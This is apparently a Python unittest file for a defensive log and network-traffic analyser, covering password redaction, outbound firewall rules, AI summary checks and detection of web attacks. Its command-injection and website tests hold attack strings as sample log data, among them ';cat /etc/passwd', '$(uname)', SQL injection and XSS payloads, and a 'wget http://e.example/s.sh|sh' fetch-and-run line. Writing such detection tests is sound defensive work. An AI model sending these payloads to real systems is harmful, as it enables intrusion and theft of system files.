"""
Tests for the 8 confirmed issues (one test class per issue):
  1. passwords in plain-HTTP URLs are replaced with ***
  2. leak-type attacks get an OUTGOING block to the outside address
  3. uploaded text is never opened as a file path
  4. the AI summary gets the real login locations, and a wrong one falls back
  5. requests with spaces are read; unreadable ones are reported
  6. a distributed HTTP flood (many IPs, one page) is detected
  7. command injection is detected
  8. website findings are grouped into one card per attacker
Run:  py -m unittest tests.test_eight_fixes -v
"""
import io
import json
import re
import unittest
from datetime import datetime, timedelta, timezone
from unittest import mock

from tests import support  # noqa: E402  (also puts scripts/ on the path)
import app as webapp
import capture_parser
import log_parser
import traffic_extract
import traffic_report
import website_detector
import website_log_parser
from pipeline import run_pipeline
from tests.test_review_fixes import SECRET, capture_with_get_login


def setUpModule():          # offline AI + temporary results file (tests/support.py)
    support.start()


def tearDownModule():
    support.stop()


def access_line(ip, when, request, status=200, agent="Mozilla/5.0"):
    """One Apache/Nginx combined-format line."""
    stamp = when.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{stamp}] "{request}" {status} 512 "-" "{agent}"'


T0 = datetime(2026, 11, 14, 10, 0, 0, tzinfo=timezone.utc)
SAMPLES = support.ROOT / "sample_logs"


def website_findings(text):
    unreadable = []
    reqs = website_log_parser.parse_access_text(text, unreadable=unreadable)
    return website_detector.analyze_requests(reqs, unreadable)


def upload_website(text):
    """Upload an access log through the real web route; returns (page html, result)."""
    resp = webapp.app.test_client().post(
        "/website", data={"accesslog": (io.BytesIO(text.encode()), "access.log")},
        content_type="multipart/form-data")
    rid = resp.headers["Location"].split("rid=")[1]
    page = webapp.app.test_client().get(f"/website?rid={rid}").get_data(as_text=True)
    return page, webapp.RESULTS[rid]


# --------------------------------------------------------------------------
class T1PasswordInUrl(unittest.TestCase):
    def test_password_appears_nowhere(self):
        raw = capture_with_get_login()

        extracted = traffic_extract.extract(raw)
        self.assertNotIn(SECRET, json.dumps(extracted, default=str))
        self.assertTrue(any(h["url"].endswith("password=***") for h in extracted["http"]))

        self.assertNotIn(SECRET, json.dumps(traffic_report.build_report(raw, use_ai=False)))

        rid, _err = webapp._store_capture(raw, "leak.pcap")
        client = webapp.app.test_client()
        for url in (f"/traffic/{rid}", f"/results/{rid}", f"/report/{rid}.md"):
            self.assertNotIn(SECRET, client.get(url).get_data(as_text=True), url)
        self.assertNotIn(SECRET, webapp.RESULTS_FILE.read_text(encoding="utf-8"))   # saved JSON


# --------------------------------------------------------------------------
class T2OutboundLeakRules(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        import make_sample_pcap as M
        text, _ = capture_parser.parse_capture(M.to_pcapng_bytes(M.build_packets()))
        cls.result = run_pipeline(text, "sample_capture.pcapng", is_capture=True)

    def test_dns_tunneling_blocks_outgoing_to_outside_address(self):
        rule = next(r for r in self.result["rules"] if r["attack_type"] == "dns_tunneling")
        internal = rule["ip"]
        self.assertEqual(rule["direction"], "out")
        self.assertTrue(rule["target"] and rule["target"] != internal)
        self.assertEqual(rule["ufw"], f"sudo ufw deny out to {rule['target']}")
        self.assertIn(f"-A OUTPUT -d {rule['target']}", rule["iptables"])
        self.assertIn("dir=out", rule["windows"])
        for cmd in (rule["ufw"], rule["iptables"], rule["windows"]):
            self.assertNotIn(internal, cmd)                       # never the internal PC
        self.assertIn(f"Scan {internal} for malware", rule["advice"])

    def test_all_three_leak_types_are_outbound(self):
        kinds = {r["attack_type"]: r for r in self.result["rules"]}
        # v6.3: the sample capture's ~1 MB "exfiltration" is below the capture
        # limit (20 MB, see thresholds.CAPTURE_THRESHOLDS), because a normal PC
        # uploads that much all the time. Its outbound rule is still tested with
        # a firewall log in test_review_fixes.py.
        self.assertNotIn("data_exfiltration", kinds)
        self.assertEqual(kinds["dns_tunneling"]["direction"], "out")

    def test_safety_checker_rejects_an_address_not_in_the_evidence(self):
        from rule_generator import _pipeline_checker
        threat = next(f for f in self.result["flagged"] if f["attack_type"] == "dns_tunneling")
        v = _pipeline_checker.validate_outbound("sudo ufw deny out to 8.8.4.4",
                                                threat["_threat_obj"].events)
        self.assertEqual(v.status, "REJECT")
        v = _pipeline_checker.validate_outbound("sudo ufw deny out to 127.0.0.1",
                                                threat["_threat_obj"].events)
        self.assertEqual(v.status, "REJECT")


# --------------------------------------------------------------------------
class T3TextNeverAPath(unittest.TestCase):
    def test_firewall_upload_of_a_path_reads_nothing(self):
        self.assertEqual(log_parser.parse_log_text("sample_logs/sample_ufw.log"), [])
        resp = webapp.app.test_client().post(
            "/analyze", data={"logfile": (io.BytesIO(b"sample_logs/sample_ufw.log"), "trick.log")},
            content_type="multipart/form-data")
        self.assertEqual(resp.status_code, 422)
        self.assertIn("No firewall events found", resp.get_data(as_text=True))

    def test_website_upload_of_a_path_reads_nothing(self):
        resp = webapp.app.test_client().post(
            "/website", data={"accesslog": (io.BytesIO(b"sample_logs/sample_access.log"), "trick.log")},
            content_type="multipart/form-data")
        self.assertEqual(resp.status_code, 422)

    def test_file_readers_only_take_paths(self):
        with self.assertRaises(OSError):            # text is NOT silently accepted any more
            log_parser.parse_log("SRC=1.2.3.4 this is text, not a path")


# --------------------------------------------------------------------------
class T4AiSummaryLoginPlaces(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        raw = (SAMPLES / "sample_browsing.pcap").read_bytes()
        cls.rep = traffic_report.build_report(raw, use_ai=False)

    def test_ai_gets_real_login_locations(self):
        facts = traffic_report.facts_for_summary(self.rep)
        self.assertIn("demo-shop.example (website form)", facts["unencrypted_login_locations"])
        self.assertIn("198.51.100.21 (FTP)", facts["unencrypted_login_locations"])

    def test_wrong_login_location_falls_back(self):
        wrong = {"text": "Two unencrypted logins went to neverssl.com.", "source": "groq:test"}
        with mock.patch("ai_analyzer.summarize_traffic", return_value=wrong):
            out = traffic_report.ai_summary(self.rep)
        self.assertEqual(out["source"], "built-in rules")
        self.assertIn("neverssl.com", out["note"])

    def test_other_site_in_a_later_clause_is_not_a_false_alarm(self):
        # A real Groq reply: correct login places, then another clause about a
        # blocklisted domain in the same sentence.
        right = {"text": "Two unencrypted logins were seen – one via FTP to 198.51.100.21 and "
                         "another on a plain‑HTTP form at demo‑shop.example – and the "
                         "devices reached a known blocklisted domain malware‑c2.example.",
                 "source": "groq:test"}
        with mock.patch("ai_analyzer.summarize_traffic", return_value=right):
            self.assertEqual(traffic_report.ai_summary(self.rep)["source"], "groq:test")

    def test_correct_login_location_is_kept(self):
        right = {"text": "A password was typed on demo-shop.example and on 198.51.100.21 without "
                         "encryption.", "source": "groq:test"}
        with mock.patch("ai_analyzer.summarize_traffic", return_value=right):
            self.assertEqual(traffic_report.ai_summary(self.rep)["source"], "groq:test")


# --------------------------------------------------------------------------
class T5RequestsWithSpaces(unittest.TestCase):
    def test_sql_injection_with_spaces_is_detected(self):
        text = access_line("203.0.113.70", T0, "GET /products?id=1' OR '1'='1 HTTP/1.1")
        types = {f["type"] for f in website_findings(text)}
        self.assertIn("sql_injection", types)

    def test_unreadable_requests_are_reported_not_dropped(self):
        text = "\n".join([
            access_line("203.0.113.71", T0, ""),                   # empty request
            access_line("203.0.113.71", T0, "\\x16\\x03\\x01"),     # binary junk
            access_line("192.0.2.10", T0, "GET / HTTP/1.1"),       # a normal line
        ])
        bad = [f for f in website_findings(text) if f["type"] == "malformed_request"]
        self.assertEqual(len(bad), 1)
        self.assertEqual(bad[0]["severity"], "Medium")
        self.assertEqual(bad[0]["hit_count"], 2)
        self.assertEqual(bad[0]["source_ip"], "203.0.113.71")


# --------------------------------------------------------------------------
class T6DistributedFlood(unittest.TestCase):
    def test_400_requests_from_300_ips_are_flagged(self):
        lines = []
        for minute in range(30):                                # normal background traffic
            for k in range(3):
                lines.append(access_line(f"192.0.2.{k + 1}", T0 + timedelta(minutes=minute), "GET / HTTP/1.1"))
        burst = T0 + timedelta(minutes=31)
        for n in range(400):                                    # 300 IPs, 1-2 requests each, ~10 s
            ip = f"198.51.{100 + n % 300 // 250}.{n % 300 % 250 + 1}"
            lines.append(access_line(ip, burst + timedelta(seconds=n * 0.02),
                                     "GET / HTTP/1.1", status=503 if n % 4 == 0 else 200))
        found = [f for f in website_findings("\n".join(lines)) if f["type"] == "distributed_http_flood"]
        self.assertEqual(len(found), 1)
        f = found[0]
        self.assertEqual(f["attack_name"], "Distributed HTTP flood (DDoS)")
        self.assertEqual(f["endpoint"], "/")
        self.assertGreaterEqual(f["details"]["requests"], 400)
        self.assertEqual(f["details"]["distinct_ips"], 300)
        self.assertEqual(f["confidence"], "likely")              # the 503 burst strengthens it

    def test_samples_have_no_distributed_flood(self):
        for name in ("sample_access.log", "complex_access.log"):
            types = {f["type"] for f in website_detector.run_website_detection(str(SAMPLES / name))}
            self.assertNotIn("distributed_http_flood", types, name)


# --------------------------------------------------------------------------
class T7CommandInjection(unittest.TestCase):
    def test_semicolon_cat_is_flagged(self):
        text = access_line("203.0.113.80", T0, "GET /ping?host=8.8.8.8;cat /etc/passwd HTTP/1.1")
        found = [f for f in website_findings(text) if f["type"] == "command_injection"]
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0]["severity"], "High")

    def test_other_shell_tricks_are_flagged(self):
        for req in ("GET /x?a=1|whoami HTTP/1.1", "GET /x?a=1%26%26id HTTP/1.1",
                    "GET /x?a=$(uname) HTTP/1.1", "GET /x?a=`id` HTTP/1.1",
                    "GET /x?c=wget%20http://e.example/s.sh|sh HTTP/1.1"):
            types = {f["type"] for f in website_findings(access_line("203.0.113.81", T0, req))}
            self.assertIn("command_injection", types, req)

    def test_normal_sample_traffic_is_not_flagged(self):
        for name in ("sample_access.log", "complex_access.log"):
            types = {f["type"] for f in website_detector.run_website_detection(str(SAMPLES / name))}
            self.assertNotIn("command_injection", types, name)


# --------------------------------------------------------------------------
class T8GroupedByAttacker(unittest.TestCase):
    def test_one_card_per_attacker_and_block_once(self):
        lines = [
            access_line("203.0.113.90", T0, "GET /products?id=1 UNION SELECT name FROM users HTTP/1.1"),
            access_line("203.0.113.90", T0 + timedelta(seconds=5), "GET /search?q=<script>alert(1)</script> HTTP/1.1"),
            access_line("203.0.113.90", T0 + timedelta(seconds=9), "GET /ping?host=1;whoami HTTP/1.1"),
            access_line("198.51.100.91", T0, "GET /.env HTTP/1.1"),
        ]
        with mock.patch.object(webapp, "_persist"):
            page, result = upload_website("\n".join(lines))
        groups = {g["ip"]: g for g in result["groups"]}
        self.assertEqual(set(groups), {"203.0.113.90", "198.51.100.91"})
        self.assertEqual(len(groups["203.0.113.90"]["attacks"]), 3)
        self.assertEqual(groups["203.0.113.90"]["worst"], "High")
        # every attack still has its own fix, but the block command appears ONCE per IP
        self.assertEqual(page.count("sudo ufw deny from 203.0.113.90</code>"), 1)
        self.assertEqual(len(re.findall(r"Recommended fix", page)), 4)

    def test_distributed_finding_gets_its_own_card(self):
        findings = [{"id": 1, "source_ip": "", "severity": "High", "attack_name": "Distributed HTTP flood (DDoS)",
                     "hit_count": 400, "endpoint": "/"},
                    {"id": 2, "source_ip": "203.0.113.5", "severity": "Medium", "attack_name": "X",
                     "hit_count": 1, "endpoint": "/a"}]
        groups = webapp._group_by_attacker(findings)
        self.assertEqual([g["ip"] for g in groups], ["", "203.0.113.5"])
        self.assertIsNone(groups[0]["block"])


if __name__ == "__main__":
    unittest.main()
